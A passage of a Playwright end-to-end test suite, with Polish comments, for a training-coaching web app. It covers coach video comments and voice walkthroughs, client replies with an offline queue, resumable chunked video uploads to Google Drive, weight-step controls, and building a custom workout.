  assert.equal((await p.textContent('.cnote .cn-tb')).trim(), '0:01,5');
  await p.click('.cnote .cn-tb'); await p.waitForSelector('#fv-v:not([hidden])');
  const logId = data.logs[0].id;
  assert.deepEqual(calls.filter(c => c.fn === 'filmPart').map(c => c.args[0]), [{ id: logId, start: 0 }, { id: logId, start: half }]);
  await p.waitForFunction(() => document.querySelector('#fv-v').currentTime > 1.4);
  assert.equal(await p.getAttribute('.fv-m.on', 'data-fs'), '1.5');
  assert.equal(await p.textContent('.fv-p'), 'Bez czasu');
  await p.click('[data-rate="0.5"]'); assert.equal(await p.$eval('#fv-v', v => v.playbackRate), 0.5);
  assert.deepEqual(await a11y(p), []);
  await p.click('#sheet [data-close]');
  await p.click('.cnote .cn-fb'); await p.waitForSelector('#fv-v:not([hidden])');
  assert.equal(calls.filter(c => c.fn === 'filmPart').length, 2);                 // drugi raz z pamięci strony
  await p.click('#sheet [data-close]');
  // komentarz bez filmu albo do treningu: bez przycisków; obejrzany film = przeczytany, a komentarz z tygodnia 1 jest starszy niż 2 tyg.: archiwum (5.12)
  await p.click('#nav [data-tab="trener"]'); await p.click('#cn-arch > summary'); await p.click('#cn-arch .cw.in > summary'); await p.waitForSelector('#trener .cn-l');
  assert.equal(await p.$$eval('#trener .cn-fb', b => b.length), 1);
  await ctx.setOffline(true);
  await p.evaluate(() => { FVC.clear(); });
  await p.click('#trener .cn-fb'); await p.waitForSelector('#fv-lt');
  assert.match(await p.textContent('#fv-lt'), /po połączeniu z internetem/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Omówienie filmu głosem u klienta (9.12): przycisk przy komentarzu, glosPart, głos prowadzi film i rysunki, koniec, cichy bez linii', async () => {
  const FILMB = fs.readFileSync(path.join(__dirname, 'fixtures', 'film.webm'));
  const wav = sec => { const sr = 8000, n = sr * sec, b = Buffer.alloc(44 + n * 2);           // syntetyczny głos: ton 440 Hz
    b.write('RIFF', 0); b.writeUInt32LE(36 + n * 2, 4); b.write('WAVEfmt ', 8); b.writeUInt32LE(16, 16); b.writeUInt16LE(1, 20); b.writeUInt16LE(1, 22);
    b.writeUInt32LE(sr, 24); b.writeUInt32LE(sr * 2, 28); b.writeUInt16LE(2, 32); b.writeUInt16LE(16, 34); b.write('data', 36); b.writeUInt32LE(n * 2, 40);
    for (let i = 0; i < n; i++) b.writeInt16LE(Math.round(3000 * Math.sin(2 * Math.PI * 440 * i / sr)), 44 + i * 2); return b; };
  const GLOS = wav(2.5), line = { k: 'line', c: 0, w: 4, t: 0.4, d: 0, p: [[0.1, 0.1], [0.9, 0.9]] };
  const om = { v: 1, f: 'glosabcdefghijklmnopq', dur: 2.5, mime: 'audio/wav', at: '2026-12-08T20:00:00.000Z',
    ev: [{ t: 0, k: 'play', at: 0, r: 1 }, { t: 0.4, k: 'pause', at: 0.4 }, { t: 0.5, k: 'draw', i: line }] };
  const FL = 'https://drive.google.com/file/d/abcdefghijklmnopqrstuv/view';
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_trenera: '🎙 Omówienie 0:03\nKolano do środka', film_link: FL, omowienie: JSON.stringify(om) })
    : i === 1 ? Object.assign({}, l, { film_link: FL, omowienie: JSON.stringify(om), komentarz_trenera: '' }) : l) });
  const part = (buf, st, type) => ({ b64: buf.subarray(st).toString('base64'), start: st, size: buf.length, type });
  const calls = [], api = b => b.fn === 'filmPart' ? part(FILMB, b.args[0].start, 'video/webm') : b.fn === 'glosPart' ? part(GLOS, b.args[0].start, 'audio/wav') : null;
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote'); await notesOpen(p);
  // jeden nowy komentarz (drugi, bez linii w komentarzu, jest cichy), przycisk omówienia zamiast linii „🎙”
  assert.equal(await p.$$eval('.cnote .cn-l > li', a => a.length), 1);
  assert.equal((await p.textContent('.cnote .cn-ob')).trim(), 'Omówienie · 0:03');
  assert.deepEqual(await p.$$eval('.cnote .cn-l li > p', a => a.map(e => e.textContent.trim())), ['Kolano do środka']);
  await p.click('.cnote .cn-ob'); await p.waitForSelector('#fv-om');
  await callsOf(calls, 'glosPart', 1);
  assert.deepEqual(calls.find(c => c.fn === 'glosPart').args[0], { id: data.logs[0].id, start: 0 });
  // głos gra: film bez własnych przycisków i tempa, po 0,4 s pauza na 0,4 i rysunek na płótnie
  await p.waitForFunction(() => /Pauza/.test(document.querySelector('#fv-op').textContent));
  assert.equal(await p.$eval('#fv-v', v => v.controls), false);
  assert.equal(await p.$eval('[data-rate="0.5"]', b => b.disabled), true);
  await p.waitForFunction(() => document.querySelector('#fv-or').value > 0.8);
  assert.ok(Math.abs(await p.$eval('#fv-v', v => v.currentTime) - 0.4) < 0.1);
  assert.equal(await p.$eval('#fv-v', v => v.paused), true);
  assert.equal(await p.$eval('#fv-c', c => c.hidden), false);
  assert.ok(await p.$eval('#fv-c', c => { const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; for (let i = 3; i < d.length; i += 4) if (d[i]) return true; return false; }));
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true });
    await p.screenshot({ path: path.join(SCREENS, 'film-omowienie.png') });
    await p.emulateMedia({ colorScheme: 'dark' }); await p.screenshot({ path: path.join(SCREENS, 'film-omowienie-ciemny.png') }); await p.emulateMedia({ colorScheme: 'light' }); }
  // pauza i dalej, potem koniec: przyciski filmu wracają
  await p.click('#fv-op'); await p.waitForFunction(() => /Dalej/.test(document.querySelector('#fv-op').textContent));
  await p.click('#fv-op'); await p.waitForFunction(() => /Koniec omówienia/.test(document.querySelector('#fv-os').textContent), null, { timeout: 8000 });
  assert.equal(await p.$eval('#fv-v', v => v.controls), true);
  assert.equal(await p.$eval('[data-rate="0.5"]', b => b.disabled), false);
  await p.click('#sheet [data-close]');
  // cichy komentarz (samo omówienie, bez linii w komentarzu) nie zapala kropki przy „Trener”, a przycisk ma
  assert.equal(await p.$('#nav [data-tab="trener"] .nd'), null);
  assert.deepEqual(await p.evaluate(() => cnAll().filter(n => n.quiet).map(n => [n.om.dur, cnList([n]).includes('cn-ob')])), [[2.5, true]]);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Ta sama uwaga trenera przy kilku seriach: jedna pozycja „serie 1–3”, filmy ▶ 1 / 2 / 3, chwila z numerem serii, odpowiedź do serii 1', async () => {
  const D = '2026-11-28', F = n => 'https://drive.google.com/file/d/hs' + n + 'aaaaaaaaaaaaaaaaaaaa/view';
  const lg = (s, kom) => ({ id: 'robert|5|T2|1|' + s, zapisano: D + 'T17:00:00.000Z', tydzien: 5, jednostka: 'T2', data: D, nr_cw: 1, cwiczenie: 'Hang Snatch', seria: s, kg: 50, powt: 2, rpe: 8, wykonane: 'TAK', film_link: F(s), komentarz_trenera: kom });
  const data = Object.assign({}, DATA, { cfg: { name: 'Robert', pain: false, simple: false, extra: 1 },
    plan: [{ week: 5, day: 'T2', title: 'Rwanie', date: D, order: 1, name: 'Hang Snatch', prio: 'A', sets: 3, reps: '2', kg: 50, rpe: 8, note: '', extra: 0, drop: 0 }],
    logs: [lg(1, 'Łokcie wysoko.'), lg(2, '0:01,2 Za wcześnie ręce.\nŁokcie wysoko.'), lg(3, 'Łokcie wysoko.')], sessions: [] });
  const calls = [], { ctx, p } = await page(calls, false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#nav');
  await p.click('#nav [data-tab="trener"]'); await p.waitForSelector('#trener .cn-l');
  assert.deepEqual(await p.$$eval('#trener .cn-h', a => a.map(e => e.firstChild.textContent)), ['Hang Snatch · serie 1–3']);   // raz zamiast trzy razy
  assert.match(await p.textContent('#trener .sub'), /1 komentarz · 1 nowy/);
  assert.deepEqual(await p.$$eval('#trener .cn-fb', a => a.map(b => [b.textContent.trim(), b.dataset.fv])), [1, 2, 3].map(n => ['' + n, 'L|robert|5|T2|1|' + n]));
  assert.equal((await p.textContent('#trener .cn-tb')).trim(), 's.2 · 0:01,2');
  assert.equal(await p.getAttribute('#trener .cn-tb', 'data-fv'), 'L|robert|5|T2|1|2');   // chwila otwiera film swojej serii
  assert.deepEqual(await p.$$eval('#trener .cn-l li p', a => a.map(e => e.textContent.trim())), ['s.2 · 0:01,2 Za wcześnie ręce.', 'Łokcie wysoko.']);
  assert.equal(await p.getAttribute('#trener .cn-rep', 'data-rk'), 'L|robert|5|T2|1|1');  // odpowiedź zapisze się przy serii 1
  await p.screenshot({ path: path.join(SCREENS, 'trener-uwaga-serie.png') });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Odpowiedź na komentarz trenera: pisanie, wysyłka (replyNote), zmiana, usunięcie, bez sieci przez kolejkę', async () => {
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_trenera: '0:15 Łokcie wyżej' }) : l),
    sessions: PROG.sessions.map((s, i) => i === 0 ? Object.assign({}, s, { komentarz_trenera: 'Dobry trening', odpowiedz_klienta: 'Dzięki <b>!</b>', odpowiedz_at: '2026-10-01T10:00:00.000Z' }) : s) });
  const calls = [];
  const { ctx, p } = await page(calls, false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote'); await notesOpen(p);
  await p.click('#nav [data-tab="trener"]'); await p.waitForSelector('#trener .cn-rep');
  const sesId = data.sessions[0].id, logId = data.logs[0].id;
  const rep = id => '#trener .cn-rep[data-rk="' + id + '"]';
  // wcześniejsza odpowiedź jako tekst (nie HTML), z „Zmień”; komentarz bez odpowiedzi ma „↩ Odpowiedz”
  assert.match(await p.textContent(rep('S|' + sesId)), /Twoja odpowiedź · 01\.10\s*Dzięki <b>!<\/b>\s*Zmień/);
  assert.equal((await p.textContent(rep('L|' + logId) + ' button')).trim(), 'Odpowiedz');
  await p.click(rep('L|' + logId) + ' [data-rep-ed]');
  assert.ok(await p.$eval(rep('L|' + logId) + ' textarea', t => t === document.activeElement));   // pole od razu gotowe do pisania
  await p.keyboard.type('Spróbuję z pauzą');
  assert.equal(await p.textContent(rep('L|' + logId) + ' .cnt'), '16/600');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'odpowiedz-pisanie.png') }); }
  await p.click(rep('L|' + logId) + ' [data-rep-go]');
  await p.waitForFunction(() => document.querySelector('#toast').textContent === 'Wysłano trenerowi.');
  assert.deepEqual(calls.filter(c => c.fn === 'replyNote').map(c => c.args[0]), [{ kind: 'L', id: logId, text: 'Spróbuję z pauzą' }]);
  assert.match(await p.textContent(rep('L|' + logId)), /Twoja odpowiedź · \d\d\.\d\d\s*Spróbuję z pauzą/);
  // zmiana: pole z dotychczasowym tekstem, „Anuluj” nic nie wysyła, „Usuń” czyści odpowiedź
  await p.click(rep('S|' + sesId) + ' [data-rep-ed]');
  assert.equal(await p.inputValue(rep('S|' + sesId) + ' textarea'), 'Dzięki <b>!</b>');
  await p.click(rep('S|' + sesId) + ' [data-rep-x]');
  assert.equal(calls.filter(c => c.fn === 'replyNote').length, 1);
  await p.click(rep('S|' + sesId) + ' [data-rep-ed]'); await p.click(rep('S|' + sesId) + ' [data-rep-del]');
  assert.deepEqual((await callsOf(calls, 'replyNote', 2)).pop(), { kind: 'S', id: sesId, text: '' });
  assert.equal((await p.textContent(rep('S|' + sesId) + ' button')).trim(), 'Odpowiedz');
  // pusta odpowiedź nic nie wysyła
  await p.click(rep('S|' + sesId) + ' [data-rep-ed]'); await p.click(rep('S|' + sesId) + ' [data-rep-go]');
  assert.equal(calls.filter(c => c.fn === 'replyNote').length, 2);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // bez sieci: odpowiedź czeka w kolejce i jest widoczna po ponownym otwarciu (dane z pamięci telefonu bez odpowiedzi)
  const t2 = await page([], false, { data });
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.cnote'); await notesOpen(t2.p);
  await t2.ctx.unroute('**/macros/**'); await t2.ctx.route('**/macros/**', r => r.abort());
  await t2.p.click('.cnote .cn-rep[data-rk="L|' + logId + '"] [data-rep-ed]');
  await t2.p.keyboard.type('Bez sieci');
  await t2.p.click('.cnote .cn-rep[data-rk="L|' + logId + '"] [data-rep-go]');
  await t2.p.waitForFunction(() => /Brak sieci/.test(document.querySelector('#toast').textContent));
  await t2.p.evaluate(k => { const d = JSON.parse(localStorage.getItem(k)); d.logs[0].odpowiedz_klienta = ''; localStorage.setItem(k, JSON.stringify(d)); }, 'd_kabc');
  await t2.p.reload(); await t2.p.waitForSelector('.cnote'); await notesOpen(t2.p);
  assert.equal(await t2.p.$('.cnote .cn-rep[data-rk="L|' + logId + '"]'), null, 'komentarz z odpowiedzią jest przeczytany (1.12)');
  await t2.p.click('#nav [data-tab="trener"]');
  assert.match(await t2.p.textContent('#trener .cn-rep[data-rk="L|' + logId + '"]'), /Bez sieci/);
  assert.equal(await t2.p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')).filter(q => q.fn === 'replyNote').length), 1);
  assert.deepEqual(t2.p.errors, []);
  await t2.ctx.close();
});

// --- kolejka filmów: wysyłka kawałkami prosto do Google, przerwana i wznowiona po ponownym otwarciu ---
test('Film w kolejce: kawałki po 8 MB, przerwa w połowie, wznowienie po ponownym otwarciu od miejsca przerwania', async () => {
  const calls = [], UP = 'https://www.googleapis.com/upload/drive/v3/files?uploadType=resumable&fields=id,webViewLink&upload_id=ABC-123';
  const api = b => b.fn === 'startUpload' ? { uploadId: 'u1', chunk: 4194304, url: UP } : b.fn === 'uploadStatus' ? { next: 8388608 } : null;
  const { ctx, p } = await page(calls, false, { data: PRO, api });
  const puts = []; let cut = true;
  await ctx.route('https://www.googleapis.com/upload/**', async r => {
    const q = r.request(), cors = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Methods': 'PUT', 'Access-Control-Allow-Headers': 'Content-Range, Content-Type' };
    if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors });
    const range = q.headers()['content-range'] || '', len = (q.postDataBuffer() || Buffer.alloc(0)).length;
    puts.push([range, len]);
    if (/^bytes 0-/.test(range)) return r.fulfill({ status: 308, headers: cors });
    if (cut) { cut = false; return r.abort('internetdisconnected'); }               // przerwa: telefon w kieszeni, brak zasięgu
    return r.fulfill({ status: 200, headers: Object.assign({ 'Content-Type': 'application/json' }, cors), body: JSON.stringify({ id: 'f9', webViewLink: 'https://drive.google.com/file/d/f9/view' }) });
  });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .cam');
  const BIG = { name: 'duzy.mp4', mimeType: 'video/mp4', buffer: Buffer.alloc(9 * 1048576 + 123, 7) };
  await p.setInputFiles('#cam-file', BIG); await p.waitForSelector('#sheet', { state: 'hidden' });
  for (let i = 0; i < 100 && puts.length < 2; i++) await p.waitForTimeout(100);     // czeka na drugi kawałek (do 10 s) zamiast sztywnych 1,5 s: na wolniejszym komputerze 8 MB szło dłużej i test padał bez powodu
  await p.waitForTimeout(300);                                                      // chwila na obsługę przerwanej wysyłki
  assert.deepEqual(puts, [['bytes 0-8388607/9437307', 8388608], ['bytes 8388608-9437306/9437307', 1048699]]);
  assert.equal(calls.filter(c => c.fn === 'logVideo').length, 0);
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .cam', b => b.classList.contains('pend')), true);
  await p.reload(); await p.waitForSelector('.set[data-o="1"]');                   // aplikacja otwarta ponownie: plik czekał w telefonie
  await p.waitForFunction(() => /Film wysłany/.test(document.querySelector('#toast').textContent), null, { timeout: 10000 });
  assert.deepEqual(calls.filter(c => c.fn === 'uploadStatus').map(c => c.args), [[UP, 9437307]]);
  assert.deepEqual(puts.slice(2), [['bytes 8388608-9437306/9437307', 1048699]]);    // tylko brakujący kawałek, nie od zera
  assert.equal(calls.filter(c => c.fn === 'startUpload').length, 1);
  assert.equal(calls.find(c => c.fn === 'logVideo').args[0].link, 'https://drive.google.com/file/d/f9/view');
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .cam', b => b.classList.contains('pend')), false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- układ: zwijanie ćwiczeń, opcje w tabeli, zmiana przechodzi na kolejne serie, zapomniany start zegara ---
test('Karta ćwiczenia: wiersze „+”, kg → talerze, zmiana na kolejne serie, zwijanie samo i ręcznie, zegar po 4 h', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('[data-copy]'), null);                                   // „Jak 1. seria” zastąpione
  assert.deepEqual(await p.$$eval('.card[data-card="1"] .ghost', b => b.map(x => x.textContent.trim().replace(/\s+/g, ' '))), ['+ rozgrzewka', '+ seria (1)', '+ drop set']);
  await p.click('.card[data-card="1"] .kgb'); assert.equal(await p.textContent('#sheet-t'), 'Talerze'); await p.click('#sheet [data-close]');
  await p.fill('.set[data-o="1"][data-s="1"] .kg', '55'); await p.dispatchEvent('.set[data-o="1"][data-s="1"] .kg', 'change');
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="p"] .kg', i => i.map(x => x.value || x.dataset.ph)), ['55', '55', '55']);
  await p.fill('.set[data-o="1"][data-s="3"] .kg', '50'); await p.dispatchEvent('.set[data-o="1"][data-s="3"] .kg', 'change');
  await p.fill('.set[data-o="1"][data-s="1"] .kg', '60'); await p.dispatchEvent('.set[data-o="1"][data-s="1"] .kg', 'change');
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="p"] .kg', i => i.map(x => x.value || x.dataset.ph)), ['60', '60', '50']);   // inną wartość zostawia
  await p.evaluate(() => { const m = tGet(); m[skey()] = Date.now() - 6 * 864e5; tSet(m); tick(); });      // start sprzed 6 dni
  assert.equal(await p.textContent('#stats .clock'), '–');
  await p.click('[data-all="1"]');
  assert.match(await p.textContent('#stats .clock'), /^00:0\d$/);                 // pierwsza zapisana seria liczy od teraz
  await p.click('.allq [data-q=""]');                                              // „Jak ciężko było?” → Pomiń: serie bez oceny
  await p.waitForSelector('.card[data-card="1"].fold', { timeout: 3000 });        // ostatnia seria → ćwiczenie się zwija
  assert.match(await p.textContent('.card[data-card="1"] .fsum'), /^3 z 3 serii · [\d ]+ kg · ✓ · {2}pierwszy wynik$/);
  assert.equal(await p.getAttribute('.card[data-card="1"] .fold-b', 'aria-expanded'), 'false');
  assert.equal(await p.isVisible('.set[data-o="1"][data-s="1"]'), false);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.card[data-card="1"]', e => { e.scrollIntoView({ block: 'center' }); document.querySelector('#toast').style.display = 'none'; }); await p.screenshot({ path: path.join(SCREENS, 'zwiniete.png') }); }
  await p.click('.card[data-card="1"] .fold-b');                                   // otwarcie ręczne zostaje po ponownym wejściu
  assert.equal(await p.isVisible('.set[data-o="1"][data-s="1"]'), true);
  await p.reload(); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('.card[data-card="1"].fold'), null);
  await p.click('.card[data-card="2"] .fold-b');                                   // niezrobione też można zwinąć
  assert.equal(await p.$eval('.card[data-card="2"]', c => c.classList.contains('fold')), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Pasek skoku ciężaru i „jak poprzednia”: +2,5 / +5, wybór skoku, ✓ przenosi na kolejne, ręczne wartości zostają', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.step[data-o="1"]');
  const kgs = () => p.$$eval('.set[data-o="1"][data-k="p"] .kg', i => i.map(x => x.value || x.dataset.ph + '*'));
  assert.deepEqual(await kgs(), ['50*', '50*', '50*']);                         // * = propozycja w placeholderze (szara), pole puste
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="p"] .kg', i => i.map(x => x.placeholder + '|' + x.inputMode)), ['50|decimal', '50|decimal', '50|decimal']);
  assert.equal(await p.$eval('.step[data-o="1"]', s => s.previousElementSibling.dataset.s), '1');
  await p.click('.step[data-o="1"] [data-d="2.5"]');
  assert.deepEqual(await kgs(), ['52,5', '52,5*', '52,5*']);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.equal(await p.$eval('.step[data-o="1"]', s => s.previousElementSibling.dataset.s), '2');   // pasek przechodzi do następnej serii
  assert.equal(await p.textContent('.step[data-o="1"] b'), '52,5 kg');
  await p.click('.step[data-o="1"] [data-d="5"]');
  assert.deepEqual(await kgs(), ['52,5', '57,5', '57,5*']);
  await p.click('.step[data-o="1"] .skb'); await p.waitForSelector('#sheet [data-skok]');   // skok do wyboru, zapamiętany dla ćwiczenia
  assert.equal(await p.textContent('#sheet [data-skok][aria-pressed="true"]'), '2,5 kg');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'skok-wybor.png') }); }
  await p.click('#sheet [data-skok="1"]');
  assert.ok(await p.$eval('#sheet', s => s.hidden));
  assert.deepEqual(await p.$$eval('.step[data-o="1"] [data-d]', b => b.map(x => x.textContent)), ['−2', '−1', '+1', '+2']);
  assert.match(await p.textContent('.step[data-o="1"] .skb'), /57,5 kg.*skok 1 kg/);
  await p.click('.step[data-o="1"] [data-d="-1"]');
  assert.deepEqual(await kgs(), ['52,5', '56,5', '56,5*']);
  assert.deepEqual(await p.evaluate(() => Object.values(JSON.parse(localStorage.getItem('skok_kabc')))), [1]);
  // skok domyślny dla wszystkich ćwiczeń: wyjątek zostaje, reszta idzie za domyślnym
  const lab = o => p.$$eval(`.step[data-o="${o}"] [data-d]`, b => b.map(x => x.textContent)), two = await p.$$eval('.step', s => s.map(x => x.dataset.o).find(o => o !== '1'));
  await p.click('#umore'); await p.click('#u-step'); assert.equal(await p.$('#sheet [data-skw]'), null);
  await p.click('#sheet [data-skok="5"]');
  assert.deepEqual([await lab(1), await lab(two)], [['−2', '−1', '+1', '+2'], ['−10', '−5', '+5', '+10']]);
  await p.click('.step[data-o="1"] .skb'); await p.click('#sheet #sk-def');         // powrót do domyślnego
  assert.deepEqual(await lab(1), ['−10', '−5', '+5', '+10']);
  await p.click('.step[data-o="1"] .skb'); await p.click('#sheet [data-skw="1"]');
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'skok-wszystkie.png') });
  await p.click('#sheet [data-skok="1.25"]');
  assert.deepEqual([await lab(1), await lab(two)], [['−2,5', '−1,25', '+1,25', '+2,5'], ['−2,5', '−1,25', '+1,25', '+2,5']]);
  await p.fill('.set[data-o="1"][data-s="3"] .kg', '40'); await p.dispatchEvent('.set[data-o="1"][data-s="3"] .kg', 'change');
  await p.fill('.set[data-o="1"][data-s="2"] .reps', '6'); await p.dispatchEvent('.set[data-o="1"][data-s="2"] .reps', 'change');
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(80);
  assert.deepEqual(await kgs(), ['52,5', '56,5', '40']);                          // ręczne 40 zostaje
  assert.equal(await fval(p, '.set[data-o="1"][data-s="3"] .reps'), '6');    // powtórzenia poszły za serią 2
  assert.equal(await p.textContent('.step[data-o="1"] b'), '40 kg');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.step[data-o="1"]', e => e.scrollIntoView({ block: 'center' })); await p.screenshot({ path: path.join(SCREENS, 'skok.png') }); }
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Pasek przerwy leży na menu, nie nachodzi na nie', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForSelector('#rest:not([hidden])');
  const g = await p.evaluate(() => { const r = document.querySelector('#rest').getBoundingClientRect(), n = document.querySelector('.nav').getBoundingClientRect(); return [Math.round(r.bottom * 2) / 2, Math.round(n.top * 2) / 2]; });
  assert.equal(g[0], g[1]);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'przerwa.png'), clip: { x: 0, y: 844 - 160, width: 390, height: 160 } }); }
  await ctx.close();
});

// --- własny trening klienta ---
test('Własny trening: Plan → wyszukiwarka z bazy, własna nazwa, zapis W1, trening jak każdy, „+ ćwiczenie”, ponowne otwarcie', async () => {
  const calls = [], data = Object.assign({}, DATA, { plan: DATA.plan.slice(), exNames: [['Hammer Curl', 'https://example.test/hc', 'biceps'], ['EZ-Curl', 'https://example.test/ez', 'biceps'], ['Barbell Curl', '', 'biceps'], ['Pull-up', 'https://example.test/pu', 'plecy; biceps'], ['Plank', '', 'brzuch']] });
  const api = b => {                                                             // serwer: zapis jednostki do Planu
    if (b.fn === 'getExNames') return data.exNames;
    if (b.fn !== 'addOwnUnit') return null;
    const u = b.args[0];
    data.plan = data.plan.filter(r => !(r.week === u.week && r.day === u.day)).concat(u.exercises.map((e, i) => ({ week: u.week, day: u.day, title: 'Własny · ' + u.title, date: u.date, order: i + 1,
      name: e.name, prio: 'A', sets: e.sets, reps: e.reps, pct: null, kg: e.kg === '' ? '' : Number(e.kg.replace(',', '.')), rpe: '', note: '', extra: null, drop: 0, group: '', block: '', swaps: [], infos: [], parts: [], own: true })));
    return { ok: true };
  };
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('#nav [data-tab="plan"]'); await p.click('#own-new');
  assert.equal(await p.textContent('#sheet-t'), 'Własny trening');
  assert.match(await p.textContent('#ow-res'), /Z Twojego planu/);                // pusto: ćwiczenia z planu
  await p.waitForFunction(() => EXN.list.length > 0);                          // nazwy z bazy pobrane dopiero teraz
  await owFill(p, '#ow-q', 'curl');
  assert.deepEqual(await p.$$eval('#ow-res .ow-add', b => b.map(x => x.textContent.trim())), ['Hammer Curlfilm', 'EZ-Curlfilm', 'Barbell Curl', '+ Dodaj „curl” jako nowe ćwiczenie']);
  await p.click('#ow-res .ow-add[data-n="Hammer Curl"]');
  await owFill(p, '#ow-q', 'Wznosy z gumą');
  await p.click('#ow-res .ow-new');
  await owFill(p, '#ow-list [data-i="1"][data-f="sets"]', '2');
  await owFill(p, '#ow-list [data-i="0"][data-f="kg"]', '12,5');
  assert.match(await p.textContent('#ow-when'), /^Dziś, .* · bez tytułu/); await p.click('#ow-when'); await p.fill('#ow-title', 'Ramiona'); await p.click('#ow-when');
  assert.match(await p.textContent('#ow-when'), /· Ramiona/); assert.equal(await p.textContent('#ow-n'), '2');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'wlasny.png') }); }
  await p.click('#ow-save');
  await p.waitForSelector('#sheet', { state: 'hidden' });
  const u = calls.find(c => c.fn === 'addOwnUnit').args[0];
  assert.deepEqual([u.week, u.day, u.title, u.exercises], [1, 'W1', 'Ramiona', [{ name: 'Hammer Curl', sets: 3, reps: '10', kg: '12,5' }, { name: 'Wznosy z gumą', sets: 2, reps: '10', kg: '' }]]);
  assert.match(await p.textContent('#eyebrow'), /W1/);
  assert.equal(await p.textContent('#title'), 'Własny · Ramiona');
  assert.deepEqual(await p.$$eval('.card .fold-b .cn', e => e.map(x => x.textContent)), ['Hammer Curl', 'Wznosy z gumą']);
  assert.equal(await fval(p, '.set[data-o="1"][data-s="1"] .kg'), '12,5');
  assert.equal(await p.getAttribute('.card[data-card="1"] a.inf', 'href'), 'https://example.test/hc');   // film „Jak wykonać” od razu, bez czekania na serwer
  assert.equal((await p.$$('.card[data-card="2"] a.inf')).length, 0);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(80);
  assert.deepEqual((({ day, order, set, name }) => ({ day, order, set, name }))(lastSet(calls)), { day: 'W1', order: 1, set: 1, name: 'Hammer Curl' });
  // „Dodaj ćwiczenie” widoczne w trzech miejscach: karta pod listą, „⋯” jednostki, tryb skupienia (na każdym kroku)
  assert.match(await p.textContent('#own-add'), /Dodaj ćwiczenie/);
  await p.click('#umore'); await p.click('#u-add');
  assert.equal(await p.textContent('#sheet-t'), 'Dodaj ćwiczenie');
  await p.evaluate(() => closeSheet()); await p.waitForSelector('#sheet', { state: 'hidden' });
  await p.evaluate(() => fxSet(true)); await p.waitForSelector('#fx-add');
  await p.click('#fx-add'); assert.equal(await p.textContent('#sheet-t'), 'Dodaj ćwiczenie');
  await p.evaluate(() => closeSheet()); await p.waitForSelector('#sheet', { state: 'hidden' });
  await p.evaluate(() => fxSet(false));
  await p.click('#own-add');
  assert.equal(await p.textContent('#sheet-t'), 'Dodaj ćwiczenie');
  assert.equal((await p.$$('#ow-list .ow-it.old')).length, 2);                  // istniejących nie da się usunąć
  await owFill(p, '#ow-q', 'pull'); await p.click('#ow-res .ow-add[data-n="Pull-up"]');
  // przeglądanie po partii (kafle regionów → lista; z planu najpierw, potem z filmem) i ćwiczenie na czas
  assert.deepEqual(await p.$$eval('#ow-res [data-pkr]', b => b.map(x => x.dataset.pkr)), ['plecy', 'ramiona', 'brzuch']);
  await p.click('#ow-res [data-pkr="ramiona"]');
  assert.equal(await p.getAttribute('#ow-q', 'placeholder'), 'szukaj w: Ramiona');
  assert.deepEqual(await p.$$eval('#ow-res .ow-add', b => b.map(x => x.dataset.n)), ['Hammer Curl', 'EZ-Curl', 'Pull-up', 'Barbell Curl']);
